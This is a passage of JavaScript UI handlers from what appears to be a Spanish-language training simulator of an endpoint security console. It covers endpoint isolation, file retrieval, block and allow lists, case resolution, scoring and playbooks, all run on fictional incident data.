    cside: t => { S.cside = t; render(); emit(`cside:${t}`); }, etab: t => { S.etab = t; render(); emit(`etab:${t}`); }, ctab: t => { S.ctab = t; render(); emit(`ctab:${t}`); },
    zoom: d => { S.zoom = d === 'fit' ? 1 : Math.min(1.6, Math.max(0.5, (S.zoom || 1) + (d === 'in' ? 0.2 : -0.2))); render(); },
    tscale: t => { S.tscale = t; render(); }, rowidx: () => { S.rowid = null; render(); },
    copyproc: () => { const i = issue(S.issue), ch = chainOf(i), n = ch.nodes.find(x => x.id === S.node) || ch.nodes.find(x => x.issues.includes(i.alert_id)); copy(Object.entries(procOf(ch, n, i.host_name)).map(([k, v]) => `${k}: ${v}`).join('\n'), 'Process Details'); },
    dbgcopy: () => copy(JSON.stringify(debugObj(issue(S.dbg)), null, 2), 'JSON del issue'),
    pbopen: id => { if (Number(id) === S.issue && S.running) go('playbook'); else api.toast('Ese playbook ya terminó: su Work Plan está en el panel del issue'); },
    rawlog: id => { const i = issue(id), c = i.cloud; dialog('Raw Log', `<pre class="cx-json">${esc(JSON.stringify({ eventVersion: '1.09', eventSource: 'sts.amazonaws.com', eventName: 'AssumeRole', awsRegion: 'us-east-1', sourceIPAddress: c.ip, userAgent: c.ua, userIdentity: { type: 'IAMUser', userName: c.invoker, accountId: c.account }, requestParameters: { roleArn: `arn:aws:iam::${c.account}:role/${i.user_name}`, roleSessionName: 'cli-session' }, responseElements: { assumedRoleUser: { arn: `arn:aws:sts::${c.account}:assumed-role/${i.user_name}/cli-session` } }, eventTime: new Date(i._time).toISOString() }, null, 2))}</pre>`, 'cancel', 'Close'); emit('rawlog'); },
    menu: (kind, id, el) => { S.alt = false; S.icell = null; const r = el.getBoundingClientRect(); openMenu(kind, id, r.left - 200, r.bottom); },
    sub: (key, el) => { document.querySelectorAll('#cxMenu .cx-sub').forEach(d => { const me = d.contains(el), b = d.firstElementChild; d.lastElementChild.hidden = !me; b.setAttribute('aria-expanded', me); }); target(); },
    istatus: (id, s) => { issue(id).status = s; render(); emit(`istatus:${s}`); }, isev: (id, s) => { issue(id).severity = s; render(); },
    card: id => { S.issue = Number(id); S.node = null; S.screen = 'causality'; render(); emit(`card:${id}`); emit('card'); },
    time: id => { S.issue = Number(id); S.node = null; S.screen = 'timeline'; render(); emit(`timeline:${id}`); },
    node: id => { S.node = id; render(); emit(`node:${id}`); }, dot: id => { S.node = id; S.rowid = id; render(); emit('dot'); },
    act: (type, name) => { remote(type, name); emit(`act:${type}`); },
    // All Endpoints: selección, orden, filtros, iconos de arriba y atajos de la fila
    esel: n => { const i = S.esel.indexOf(n); if (i < 0) S.esel.push(n); else S.esel.splice(i, 1); render(); emit(`esel:${n}`); emit(`esel:${S.esel.length}`); },
    eselall: () => { const l = eShown().map(e => e.endpoint_name); S.esel = l.every(n => S.esel.includes(n)) ? [] : l; render(); },
    eunsel: () => { S.esel = []; render(); },
    esort: k => { S.esort = { k, dir: S.esort && S.esort.k === k ? -S.esort.dir : 1 }; render(); emit('esort'); },
    efunnel: k => {
      const f = S.efl.find(x => x.k === k && x.op === '=');
      S.efvals = [...new Set(eAll().map(e => String(evalue(e, k) || '')).filter(Boolean))].sort();
      S.efv = Object.fromEntries(S.efvals.map((v, i) => [i, f ? f.vs.includes(v) : true]));
      dialog(`${ECOLS[k]} =`, `<p class="cx-muted">Marca los valores que quieres ver. Si marcas todos, la columna queda sin filtro.</p>${S.efvals.map((v, i) => `<label class="cx-chk"><input type="checkbox" data-cx-f="efv.${i}" ${S.efv[i] ? 'checked' : ''}> ${esc(v)}</label>`).join('')}`, `do-efunnel|${k}`, 'Apply');
      emit('ask:efunnel');
    },
    'do-efunnel': k => {
      const vs = S.efvals.filter((v, i) => S.efv[i]), n = S.efl.findIndex(x => x.k === k && x.op === '=');
      if (n >= 0) S.efl.splice(n, 1);
      if (vs.length && vs.length < S.efvals.length) S.efl.splice(n < 0 ? S.efl.length : n, 0, { k, op: '=', vs });
      closeDialog(); render(); emit('efilter');
    },
    eflx: n => { S.efl.splice(Number(n), 1); render(); emit('efilter'); },
    eclear: () => { S.efl = []; render(); emit('efilter'); },
    esave: () => { if (S.screen === 'endpoints') S.esaved = S.efl.map(f => ({ ...f, vs: f.vs.slice() })); api.toast('Filtro guardado: Revert vuelve a él'); emit('esave'); },
    erevert: () => { S.efl = S.esaved.map(f => ({ ...f, vs: f.vs.slice() })); render(); emit('erevert'); },
    eor: () => api.toast('+OR agrega una condición alternativa: se ven las filas que cumplen una u otra. En el simulador, usa el embudo ⏷ de cada columna.'),
    etokens: () => { dialog('Tokens and Passwords', `<p>Aquí se generan contraseñas y tokens temporales para el agente: por ejemplo, para desinstalarlo o para tareas de soporte en el propio equipo. Así nadie los necesita guardar.</p><p>Token generado: <code>${hexOf('token-' + S.anext, 24)}</code> · válido 24 horas.</p>`, 'cancel', 'Close'); emit('ask:tokens'); },
    eexport: () => {
      const cols = ecols(), csv = [cols.map(k => ECOLS[k]), ...eShown().map(e => cols.map(k => evalue(e, k)))].map(r => r.map(x => `"${String(x).replace(/"/g, '""')}"`).join(',')).join('\n');
      const a = document.createElement('a'); a.href = URL.createObjectURL(new Blob([csv], { type: 'text/csv' })); a.download = 'endpoints.csv'; a.click();
      api.toast('endpoints.csv descargado: solo las filas y columnas que se ven'); emit('export');
    },
    erefresh: () => { render(); api.toast('Tabla actualizada'); emit('refresh'); },
    ecols: () => { dialog('Column manager', `<p class="cx-muted">Marca las columnas que quieres ver.</p>${Object.entries(ECOLS).map(([k, l]) => `<label class="cx-chk"><input type="checkbox" data-cx-f="ecolv.${k}" data-cx-r ${S.ecolv[k] ? 'checked' : ''} ${k === 'name' ? 'disabled' : ''}> ${l}</label>`).join('')}`, 'cancel', 'Close'); emit('ask:ecols'); },
    qiso: n => ACT.isolate(n), qterm: n => ACT.terminal(n), qasset: n => ACT.easset(n),
    eissues: n => { S.ichips = [{ k: 'host_name', op: '=', v: n }]; S.filter = 'active'; go('issues'); emit('edata:issues'); },
    // Endpoint Control: administra el agente
    einter: n => api.toast(`Open in interactive mode: abre ${n} en una vista interactiva de la consola.`),
    ealias: n => { S.ealias = ep(n).alias; dialog('Change Endpoint Alias', `<p>El alias es un nombre fácil de recordar. No cambia el nombre real del equipo.</p><label>Alias <input class="cx-in" data-cx-f="ealias" value="${esc(S.ealias)}" placeholder="Notebook de Finanzas"></label>`, `do-ealias|${n}`, 'Save'); emit('ask:alias'); },
    'do-ealias': n => { ep(n).alias = S.ealias.trim(); S.ecolv.alias = true; closeDialog(); render(); api.toast('Alias guardado: mira la columna Endpoint Alias'); emit('alias'); },
    eproxy: n => dialog('Set Agent Proxy', `<p>El agente de <b>${esc(n)}</b> saldrá a Cortex a través de este proxy.</p><label>Proxy (dirección:puerto) <input id="cxProxy" class="cx-in" value="proxy.acme.local:8080"></label>`, `do-eproxy|${n}`, 'Save'),
    'do-eproxy': n => { const p = val('cxProxy'); closeDialog(); remote('Set Agent Proxy', n, null, `Set proxy ${p} on ${n}`); render(); },
    ecap: n => dialog('Disable Capabilities', `<p>Apaga funciones del agente en <b>${esc(n)}</b> sin quitar la protección.</p>${['Live Terminal', 'Script Execution', 'File Retrieval'].map(c => `<label class="cx-chk"><input type="checkbox" class="cxCap" value="${c}"> ${c}</label>`).join('')}`, `do-ecap|${n}`, 'Save'),
    'do-ecap': n => { const c = [...document.querySelectorAll('#cxDlg .cxCap:checked')].map(x => x.value); closeDialog(); if (!c.length) return api.toast('No marcaste ninguna función'); remote('Disable Capabilities', n, null, `Disable ${c.join(', ')} on ${n}`); render(); },
    euninst: n => { dialog('Uninstall Agent', `<p>Se desinstalará el agente de <b>${esc(n)}</b>. El equipo queda <b>sin protección</b> y pasa a Uninstalled.</p><p class="cx-muted">Con el filtro Endpoint Status = Connected, Disconnected deja de verse en la tabla.</p>`, `do-euninst|${n}`, 'Uninstall'); emit('ask:uninstall'); },
    'do-euninst': n => { closeDialog(); remote('Uninstall Agent', n, e => { e.endpoint_status = 'UNINSTALLED'; e.operational_status = 'UNPROTECTED'; e.isolated = false; }); S.esel = S.esel.filter(x => x !== n); render(); emit('uninstalled'); },
    edel: n => { dialog('Delete Endpoint', `<p><b>${esc(n)}</b> desaparece de la consola. No desinstala el agente: si vuelve a conectarse, aparece otra vez.</p>`, `do-edel|${n}`, 'Delete'); emit('ask:delete'); },
    'do-edel': n => { ep(n).deleted = true; S.esel = S.esel.filter(x => x !== n); closeDialog(); render(); api.toast(`${n} borrado de la consola`); emit('deleted'); },
    // Security Operations: Retrieve Endpoint Files pide qué traer
    eretr: n => {
      const e = ep(n), mine = OS[e.os_type], def = n === 'WS-FIN-07' ? 'C:\\Users\\mrojas\\AppData\\Roaming\\upd.dll' : '';
      dialog('Retrieve Endpoint Files', `<p>Escribe la ruta completa de cada archivo que quieres traer de <b>${esc(n)}</b>, en el campo de su sistema operativo (uno por línea).</p>${['Windows', 'Linux', 'macOS'].map(o => `<label>${o} <textarea class="cx-in cxPath" rows="2" ${o === mine ? '' : 'disabled'}>${o === mine ? esc(def) : ''}</textarea></label>`).join('')}<p class="cx-muted">Cuando termine, el archivo se baja desde Action Center → Additional data → Download files.</p>`, `do-eretr|${n}`, 'Retrieve');
      emit('ask:retrieve');
    },
    'do-eretr': n => {
      const p = [...document.querySelectorAll('#cxDlg .cxPath')].flatMap(x => x.value.split('\n')).map(x => x.trim()).filter(Boolean);
      closeDialog();
      if (!p.length) return api.toast('Escribe al menos una ruta');
      const a = remote('Retrieve Endpoint Files', n, null, `Retrieve ${p.length} file${p.length > 1 ? 's' : ''} from ${n}`);
      a.params = p.join('; '); a.files = `files_${n}.zip`; render(); emit('act:Retrieve Endpoint Files');
    },
    // Endpoint Data: solo mirar
    easset: n => {
      const e = ep(n), p = policyFor(e);
      dialog(`Asset View · ${esc(n)}`, `<dl class="cx-kv">${[['Endpoint Type', evalue(e, 'type')], ['Endpoint Status', evalue(e, 'status')], ['Operational Status', evalue(e, 'op')], ['Operating System', e.os_full], ['IP Address', e.ip_address], ['User', e.user || '—'], ['Group', e.group_names], ['Agent Version', e.agent_version], ['Policy', p ? p.name : '—'], ['Last Seen', fmtDate(e.last_seen)]].map(([k, v]) => `<dt>${k}</dt><dd>${esc(v)}</dd>`).join('')}</dl><p class="cx-muted">Solo lectura: mirar el activo no cambia nada en el equipo.</p>`, 'cancel', 'Close');
      emit('edata:asset');
    },
    erisk: n => {
      const l = S.issues.filter(i => i.host_name === n), w = { critical: 40, high: 25, medium: 10, low: 5 }, score = Math.min(100, l.reduce((t, i) => t + (w[i.severity] || 2), 0));
      dialog(`Host Risk View · ${esc(n)}`, `<p>Risk score: <b class="${score >= 70 ? 'bad' : ''}">${score}</b> / 100</p>${l.length ? `<p>Lo sube:</p><ul>${l.map(i => `<li>${sev(i.severity)} ${esc(i.alert_name)}</li>`).join('')}</ul>` : '<p>Sin issues recientes: riesgo bajo.</p>'}<p class="cx-muted">Solo lectura.</p>`, 'cancel', 'Close');
      emit('edata:risk');
    },
    ecases: n => { const ids = [...new Set(S.issues.filter(i => i.host_name === n).map(i => i.incident_id))].filter(id => caseById(id)); dialog(`Cases · ${esc(n)}`, ids.length ? `<ul>${ids.map(id => `<li>${link(`case|${id}`, `Case ID-${id}`)} ${esc(caseById(id).name)}</li>`).join('')}</ul>` : '<p>Este equipo no está en ningún caso.</p>', 'cancel', 'Close'); emit('edata:cases'); },
    epol: n => { const e = ep(n), p = policyFor(e); dialog(`Endpoint Policy · ${esc(n)}`, p ? `<p>Recibe la política <b>${esc(p.name)}</b> (${esc(p.target)}).</p><p>Malware: ${esc(p.malware)} · Restrictions: ${esc(p.restr)}</p>` : `<p>Ninguna regla del simulador apunta a ${esc(OS[e.os_type])}: recibe la política por defecto de su plataforma.</p>`, 'cancel', 'Close'); emit('edata:policy'); },
    eacts: n => { S.aview = 'all'; S.aflt = n; S.aarch = true; go('actions'); emit('edata:actions'); },
    elogs: n => { openQuery({ name: `Endpoint logs ${n}`, xql: `dataset = xdr_data\n| filter agent_hostname = "${n}"\n| sort desc _time\n| limit 100` }); emit('edata:logs'); },
    ecopy: (n, k) => copy(String(evalue(ep(n), k) || ''), 'Texto'),
    erow: n => { const e = ep(n); copy(ecols().map(k => evalue(e, k)).join('\t'), 'Fila'); },
    eshow: (n, k, how) => { S.efl.push({ k, op: how === 'show' ? '=' : '!=', vs: [String(evalue(ep(n), k) || '')] }); render(); emit(`eshow:${how}`); },
    eql: n => api.toast(`Quick Launcher (Ctrl+Shift+X) abierto con "${n}": desde ahí se busca o se actúa sobre el equipo`),
    einv: n => { S.efl = [{ k: 'name', op: '=', vs: [n] }]; go('endpoints'); emit('edata:inventory'); },
    // Action Center
    acopen: () => { S.acopen = !S.acopen; render(); emit('acopen'); },
    aview: v => { S.aview = v; S.acopen = S.acopen || APPLIED.includes(v); S.screen = 'actions'; render(); emit(`aview:${v}`); },
    asel: id => { id = Number(id); const i = S.asel.indexOf(id); if (i < 0) S.asel.push(id); else S.asel.splice(i, 1); render(); },
    aunsel: () => { S.asel = []; render(); }, isounsel: () => { S.isosel = ''; render(); }, adunsel: () => { S.adsel = false; render(); },
    aarchx: () => { S.aarch = false; render(); emit('aarch'); }, afltx: () => { S.aflt = ''; render(); }, aclear: () => { S.aarch = false; S.aflt = ''; render(); },
    adet: id => { S.adet = Number(id); S.adsel = false; S.screen = 'adetail'; render(); emit(`adet:${id}`); },
    aarc: id => { const a = actById(id); a.archived = !a.archived; S.asel = []; render(); api.toast(a.archived ? 'Acción archivada: con el filtro Archived = No deja de verse' : 'Acción restaurada'); emit('archive'); },
    acopy: (id, w) => { const a = actById(id); copy(w ? a.target : a.desc, 'Texto'); },
    arow: (id, w) => { const a = actById(id), e = a.target && ep(a.target); copy(w && e ? [e.endpoint_name, e.ip_address, a.status].join('\t') : [fmtDate(a.ts), a.type, a.desc, a.status].join('\t'), 'Fila'); },
    adl: id => { api.toast(`${actById(id).files} descargado: trae lo que la acción sacó del equipo`); emit('download'); },
    eisoc: n => { S.eisocv = ep(n).isoComment || ''; dialog('Edit Isolation Comment', `<label>Comment <input class="cx-in" data-cx-f="eisocv" value="${esc(S.eisocv)}" placeholder="Por qué se aisló"></label>`, `do-eisoc|${n}`, 'Save'); emit('ask:isocomment'); },
    'do-eisoc': n => { ep(n).isoComment = S.eisocv.trim(); closeDialog(); render(); emit('isocomment'); },
    isolate: name => { dialog('Isolate Endpoint', `<p><b>${esc(name)}</b> quedará sin red. Solo podrá comunicarse con Cortex.</p><p>${ep(name).endpoint_status === 'CONNECTED' ? 'La persona que lo usa perderá la conexión.' : 'Está desconectado: la acción esperará hasta que vuelva.'}</p>`, `do-isolate|${name}`, 'Isolate'); emit('ask:isolate'); },
    'do-isolate': name => { closeDialog(); remote('Isolate', name, e => { e.isolated = true; e.isoDate = Date.now(); e.isoComment = ''; }); render(); emit(`isolated:${name}`); },
    unisolate: name => { remote('Cancel Endpoint Isolation', name, e => { e.isolated = false; }); if (S.isosel === name) S.isosel = ''; render(); emit('unisolated'); },
    terminal: name => { S.host = name; S.term = []; addAction('Live Terminal', name, 'Completed Successfully', `Initiate Live Terminal on ${name}`); go('terminal'); },
    kill: id => { S.killed[`${S.host}|${id}`] = true; render(); emit(`kill:${id}`); },
    exclude: id => { dialog('Create Exclusion', `<p>Se esconderán los issues <b>${esc(issue(id).alert_name)}</b>, los actuales y los futuros. El agente sigue protegiendo igual.</p><label>Motivo <input id="cxWhy" class="cx-in" value="Actividad normal: solo lista impresoras"></label>`, `do-exclude|${id}`, 'Create'); emit('ask:exclude'); },
    'do-exclude': id => { const name = issue(id).alert_name, why = val('cxWhy'); const hit = S.issues.filter(i => i.alert_name === name); hit.forEach(i => { i.excluded = true; }); S.exclusions.push({ name: `Issue name = ${name}`, why, n: hit.length }); closeDialog(); render(); emit('excluded'); },
    'add-star': () => { dialog('Create New Issue Starring Configuration', `<label>Configuration Name <input id="cxSName" class="cx-in" value="Servidor de archivos"></label><label>Host <select id="cxSHost" class="cx-in">${['SRV-FILE-02', 'WS-FIN-07', 'SRV-WEB-01', 'WS-HR-03'].map(h => `<option>${h}</option>`).join('')}</select></label>`, 'do-star', 'Create'); emit('ask:star'); },
    'do-star': () => { const r = { name: val('cxSName') || 'Sin nombre', field: 'host_name', value: val('cxSHost') }; S.stars.push(r); S.issues.forEach(i => { if (i.host_name === r.value) i.starred = true; }); closeDialog(); render(); emit('starred'); },
    rtab: t => { S.rulesTab = t; render(); emit(`rtab:${t}`); },
    'do-resolve': (id, x) => {
      const c = caseById(id), why = val('cxRes');
      if (!why) return api.toast('Elige un motivo en Mark This Case As');
      c.status = 'Resolved'; c.reason = why; c.upd = 0;
      wpush('Sistema', `Case ID-${c.id} status changed to Resolved - ${why}.${val('cxResC') ? `\nComment: ${val('cxResC')}` : ''}`);
      if (x) [...new Set(caseIssues(c.id).map(i => i.alert_name))].forEach(name => { const hit = S.issues.filter(i => i.alert_name === name); hit.forEach(i => { i.excluded = true; }); S.exclusions.push({ name: `Issue name = ${name}`, why: `Resolve & Create Exclusions (ID-${c.id})`, n: hit.length }); });
      closeDialog(); render(); emit('resolved'); if (x) emit('resolved:excl');
    },
    cst: (id, x) => {
      const c = caseById(id);
      if (x !== 'Resolved') { c.status = x; c.reason = ''; c.upd = 0; wpush('Sistema', `Case ID-${c.id} status changed to ${x}.`); render(); return emit(`cst:${x}`); }
      dialog(`Resolve Case Id - ${c.id}`, `<label><span class="cx-req">*</span> Mark This Case As <select id="cxRes" class="cx-in" data-cx-f="res"><option value="">Select from list</option>${['Known Issue', 'Duplicate Case', 'False Positive', 'Other', 'True Positive', 'Security Testing'].map(r => `<option value="${r}">Resolved - ${r}</option>`).join('')}</select></label>
        <label>Comment <textarea id="cxResC" class="cx-in" rows="2"></textarea></label><p><b class="cx-score">${c.score}</b> ${link('scorefb', 'Give feedback on the score')}</p>
        <p class="cx-muted">Resolve & Create Exclusions cierra el caso y además crea exclusiones: esos issues no volverán a aparecer.</p>`, `do-resolve|${c.id}`, 'Resolve', btn(`do-resolve|${c.id}|x`, 'Resolve &amp; Create Exclusions', '', 'disabled'));
      $('#cxDlg [data-cx="do-resolve|' + c.id + '"]').disabled = true;
      emit('ask:resolve');
    },
    csev: (id, x) => { caseById(id).sev = x; render(); emit(`csev:${x}`); },
    cassign: (id, u) => { caseById(id).assignee = u; render(); emit(u === 'Tú' ? 'assign' : 'cassign'); },
    cstar: id => { const c = caseById(id); c.starred = !c.starred; render(); },
    ctag: (id, k) => { S.ctag = caseById(id).tags[k].join(' | '); render(); emit('ctag'); },
    ctmore: id => { S.tmore[id] = !S.tmore[id]; render(); emit('ctmore'); },
    ctagx: () => { S.ctag = ''; render(); }, cflt: () => { S.cflt = false; render(); emit('cflt'); },
    cclear: () => { S.cflt = false; S.ctag = ''; S.cmine = false; render(); }, creset: () => { S.cflt = true; S.ctag = ''; S.cmine = false; render(); },
    cview: v => { S.cview = v; S.screen = 'cases'; render(); emit(`cview:${v}`); }, ccol: () => { S.ccol = !S.ccol; render(); },
    copen: id => { window.open(pageUrl({ cx: 'case', case: id }), '_blank', 'noopener'); },
    curl: id => copy(pageUrl({ cx: 'case', case: id }), 'URL del caso'),
    ccopy: id => { const c = caseById(id); copy([`ID-${c.id}`, c.title || c.name, (c.tags || []).map(t => t.join(' | ')).join(', '), 'Security', c.status, c.sev, c.score, c.assignee].join('\t'), 'Fila'); },
    cexcl: id => ACT.exclude(caseIssues(Number(id))[0].alert_id),
    cnew: () => { dialog('New Case', `<label>Case Name <input id="cxNC" class="cx-in" value="Phishing reportado por usuario"></label><label>Severity <select id="cxNS" class="cx-in">${SEV.slice(0, 4).map(x => `<option value="${x}">${cap(x)}</option>`).join('')}</select></label>`, 'do-cnew', 'Create'); emit('ask:cnew'); },
    'do-cnew': () => { const id = Math.max(...S.cases.map(c => c.id)) + 1; S.cases.push({ id, name: val('cxNC') || 'New case', sev: val('cxNS'), score: 0, smart: 0, upd: 0, open: 0, status: 'New', assignee: 'Unassigned', tags: [] }); closeDialog(); render(); emit('cnew'); },
    cmerge: id => { const c = caseById(id); dialog('Merge Cases', `<p>Los issues de <b>ID-${c.id}</b> pasarán al caso que elijas. ID-${c.id} quedará <b>Resolved - Duplicate Case</b>.</p><label>Merge into <select id="cxMerge" class="cx-in">${S.cases.filter(x => x.id !== c.id && x.status !== 'Resolved').map(x => `<option value="${x.id}">ID-${x.id} | ${esc(x.title || x.name)}</option>`).join('')}</select></label>`, `do-merge|${c.id}`, 'Merge'); emit('ask:merge'); },
    'do-merge': id => { const c = caseById(id), to = Number(val('cxMerge')); S.issues.filter(i => i.incident_id === c.id).forEach(i => { i.incident_id = to; }); c.status = 'Resolved'; c.reason = 'Duplicate Case'; wpush('Sistema', `Case ID-${c.id} merged into ID-${to}.`); S.caseId = to; S.cview = 'split'; closeDialog(); render(); emit('merged'); },
    mscore: id => {
      const c = caseById(id), sm = SMART[c.id] || { why: [], ins: [] }, m = c.smode || 'smart';
      dialog('Manage Case Score', `<fieldset class="cx-radios"><legend class="cx-muted">ID-${c.id}</legend><label><input type="radio" name="cxSc" value="rule" disabled> Use rule-based score</label><p class="cx-muted">There are currently no rules for this case</p>
        <label><input type="radio" name="cxSc" value="smart" ${m === 'smart' ? 'checked' : ''}> SMARTSCORE™ (Automatic score): <b>${c.smart}</b></label>
        <label><input type="radio" name="cxSc" value="manual" ${m === 'manual' ? 'checked' : ''}> Set score manually <input id="cxScN" type="number" min="0" max="100" class="cx-in" value="${c.score}" aria-label="Puntaje manual"></label></fieldset>
        <h4>The score was set by SmartScore due to the following reasons</h4><ul class="cx-why">${sm.why.map(([t, up]) => `<li><span class="${up ? 'up' : 'down'}" aria-label="${up ? 'sube' : 'baja'}">${up ? '↑' : '↓'}</span> ${t}</li>`).join('') || '<li>No reasons</li>'}</ul>
        <h4>The score is based on the following insights</h4>${sm.ins.length ? `<ul class="cx-why">${sm.ins.map(t => `<li>${t}</li>`).join('')}</ul>` : '<p>No significant insights were observed</p>'}
        <p class="cx-muted">↑ rojo: la razón sube el puntaje. ↓ azul: lo baja. Si pones el puntaje a mano, SmartScore deja de cambiarlo.</p>`, `do-score|${c.id}`, 'Apply');
      emit('ask:score');
    },
    'do-score': id => { const c = caseById(id), m = ($('#cxDlg input[name="cxSc"]:checked') || {}).value; if (m === 'manual') { const n = Math.round(Number(val('cxScN'))); if (!(n >= 0 && n <= 100)) return api.toast('El puntaje va de 0 a 100'); c.score = n; } else c.score = c.smart; c.smode = m; closeDialog(); render(); emit('score'); },
    scorefb: () => api.toast('En la consola real esto envía tu opinión para afinar SmartScore'),
    mx: () => { S.mx = !S.mx; render(); emit('mx'); },
    copyh: (ci, k) => copy(ARTIFACTS[ci][k][2], 'Hash'),
    wfrep: (ci, k) => { const a = ARTIFACTS[ci][k]; dialog(`WildFire Analysis Report · ${esc(a[0])}`, `<dl class="cx-dl"><dt>Verdict</dt><dd class="${verdict(a[1])}">${a[1]}</dd><dt>SHA256</dt><dd>${a[2]}</dd><dt>Signer</dt><dd>${a[3] || 'Unsigned'}</dd><dt>VirusTotal</dt><dd>${a[4]}</dd></dl><p>${a[1] === 'Malware' ? 'WildFire lo ejecutó en su sandbox y vio comportamiento malicioso: conexión a un C2 y persistencia en el registro.' : a[1] === 'Grayware' ? 'No es malware, pero se usa para cosas no deseadas (aquí, subir datos a una nube externa).' : 'WildFire no vio nada malicioso en este archivo.'}</p>`, 'cancel', 'Close'); },
    aql: id => { const a = ARTIFACTS[id.split('.')[0]][id.split('.')[1]]; api.toast(`Quick Launcher (Ctrl+Shift+X) abierto con "${a[0]}": desde ahí se busca o se actúa sobre el valor`); },
    aext: (id, site) => api.toast(`Abre ${ARTIFACTS[id.split('.')[0]][id.split('.')[1]][0]} en ${site}, un sitio externo. El simulador no sale a internet.`),
    asearch: id => { const a = ARTIFACTS[id.split('.')[0]][id.split('.')[1]], v = a[0]; openQuery({ name: 'XQL-QUERY', xql: a[2] ? `dataset = xdr_data\n| filter action_process_image_name = "${v}" or actor_process_image_name = "${v}"\n| fields _time, agent_hostname, actor_process_image_name, action_process_image_name, action_process_image_command_line` : `dataset = xdr_data\n| filter action_remote_ip = "${v}" or action_external_hostname = "${v}"\n| fields _time, agent_hostname, actor_process_image_name, action_remote_ip, action_external_hostname` }); },
    ahash: id => { const [ci, k] = id.split('.'), a = ARTIFACTS[ci][k], hs = [...new Set(S.issues.filter(i => a[5].includes(i.alert_id)).map(i => i.host_name).filter(Boolean))]; dialog(`Hash View · ${esc(a[0])}`, `<dl class="cx-dl"><dt>SHA256</dt><dd>${a[2]}</dd><dt>WildFire</dt><dd class="${verdict(a[1])}">${a[1]}</dd><dt>Signer</dt><dd>${a[3] || 'Unsigned'}</dd><dt>Seen on</dt><dd>${hs.join(', ') || '—'}</dd><dt>Issues</dt><dd>${a[5].length}</dd></dl>`, 'cancel', 'Close'); },
    alist: (id, which) => {
      const a = ARTIFACTS[id.split('.')[0]][id.split('.')[1]], to = which === 'block' ? S.blocklist : S.allowlist, other = which === 'block' ? S.allowlist : S.blocklist;
      if (other.includes(a[0])) other.splice(other.indexOf(a[0]), 1);
      to.push(a[0]);
      addAction(which === 'block' ? 'Add to Block List' : 'Add to Allow List', '', 'Completed Successfully', `Add ${a[0]} to the ${which} list`);
      wpush('Sistema', `${a[0]} added to the ${which === 'block' ? 'Block' : 'Allow'} list.`); render();
      api.toast(which === 'block' ? `${a[0]} quedó en la Block list: los agentes lo bloquearán en todos los equipos` : `${a[0]} quedó en la Allow list: no se bloqueará ni generará prevención`); emit(`alist:${which}`);
    },
    wnote: k => { S.war[k].note = !S.war[k].note; render(); emit('wnote'); },
    wview: k => { const w = S.war[k]; S.wview = k; dialog(`#CASE-${S.caseId}`, `<p class="cx-muted">${esc(w.who)} · Oct 14th 2026 ${w.t}${w.cmd ? ` · ${esc(w.cmd)}` : ''}</p><input id="cxWvS" class="cx-in" placeholder="Search..." aria-label="Buscar en la entrada"><pre id="cxWvP" class="cx-wview">${esc(w.text)}</pre>`, 'cancel', 'Close'); emit('wview'); },
    wtags: k => { S.wview = k; dialog('Add Tags', '<label>Tag <input id="cxWT" class="cx-in" value="evidencia"></label>', `do-wtag|${k}`, 'Add'); },
    'do-wtag': k => { const t = val('cxWT'); if (t && !S.war[k].tags.includes(t)) S.war[k].tags.push(t); closeDialog(); render(); emit('wtag'); },
    wclear: () => { S.wf = {}; S.wtag = ''; render(); },
    bang: name => { const sc = SCRIPTS.find(x => x[0] === name), n = name.split(' ')[0], el = $('#cxWarIn'); el.value = `!${n} ${sc[2].filter(a => a[0].endsWith('*')).map(a => `${a[0].slice(0, -1)}=`).join(' ')}`.trimEnd() + ' '; el.focus(); bang(el.value); emit(`bang:${n}`); },

    // Como en la consola real: primero se elige XQL Search o un formulario por tipo (Process, File, Network y Registry funcionan)
    'add-bioc': () => { const card = (a, i, n, t, off) => `<button type="button" class="cx-qcard ${off ? 'off' : ''}" data-cx="${a}"><i aria-hidden="true">${i}</i><b>${n}</b><span>${t}</span></button>`;
      dialog('Create BIOC Rule', `<div class="cx-row">${btn('bioc-xql', 'XQL Search', 'primary')}<span class="cx-muted">Escribes la condición con código.</span></div><p class="cx-muted">O eliges un formulario por tipo y llenas campos, sin código:</p><div class="cx-qcards">${card('bioc-form|process', '⚙', 'Process', 'Ejecución e inyección de procesos')}${card('bioc-form|file', '📄', 'File', 'Crear, leer, escribir, borrar o renombrar')}${card('bioc-form|network', '🌐', 'Network', 'Tráfico de entrada y salida')}${card('qno|Image Load', '🧩', 'Image Load', 'Módulos que carga un proceso', 1)}${card('bioc-form|registry', '🗝', 'Registry', 'Claves y valores del registro')}${card('qno|Event Log', '📋', 'Event Log', 'Registro de eventos de Windows', 1)}${card('qno|Network Connections', '🔗', 'Network Connections', 'Tráfico de los firewalls de Palo Alto', 1)}</div>`, 'cancel', 'Cancel'); emit('ask:bioc'); },
    corr: k => { S.corr[k].on = !S.corr[k].on; render(); },
    up: k => move(Number(k), -1), down: k => move(Number(k), 1),
    play: id => { closeDialog(); S.issue = Number(id); S.running = true; S.step = { hash: 'Completada', cond: 'Completada: Yes', ask: 'Esperando tu respuesta', close: 'Omitida' }; if (!issue(id).host_name || issue(id).alert_id !== 1003) S.step = { hash: 'Completada sin hash malicioso', cond: 'Completada: No', ask: 'Omitida', iso: 'Omitida', note: 'Omitida', close: 'Completada' }; go('playbook'); },
    answer: a => { S.step.ask = `Completada: ${a}`; S.step.note = 'Completada'; if (a === 'Yes') { S.step.iso = 'Completada'; remote('Isolate', issue(S.issue).host_name, e => { e.isolated = true; }); } else S.step.iso = 'Omitida'; wpush('Playbook', `Malware Investigation and Response: upd.dll es Malware. Aislar equipo: ${a}.`, 'cmd'); render(); emit('answer'); },
    'add-job': () => { dialog('New Job', `<label>Name <input id="cxJN" class="cx-in" value="Bloquear indicadores nuevos"></label><fieldset><legend>Trigger</legend><label><input type="radio" name="cxT" value="time" checked> Time triggered</label><label><input type="radio" name="cxT" value="feed"> Triggered by delta in feed</label></fieldset>`, 'do-job', 'Create new job'); emit('ask:job'); },
    'do-job': () => { const feed = $('#cxDlg input[name="cxT"]:checked').value === 'feed'; S.jobs.push({ name: val('cxJN') || 'Sin nombre', trigger: feed ? 'Triggered by delta in feed' : 'Time triggered', when: feed ? 'Cuando el feed cambie' : 'Cada día, 06:00', playbook: 'Block Indicators', runs: 0 }); closeDialog(); render(); emit(feed ? 'job:feed' : 'job:time'); if (!feed && mission && mission.m.id === 'job') api.toast('Ese Job va por hora. La misión pide que reaccione al feed.'); },
    'run-job': k => { S.jobs[k].runs++; render(); api.toast('Job ejecutado'); emit('run-job'); },
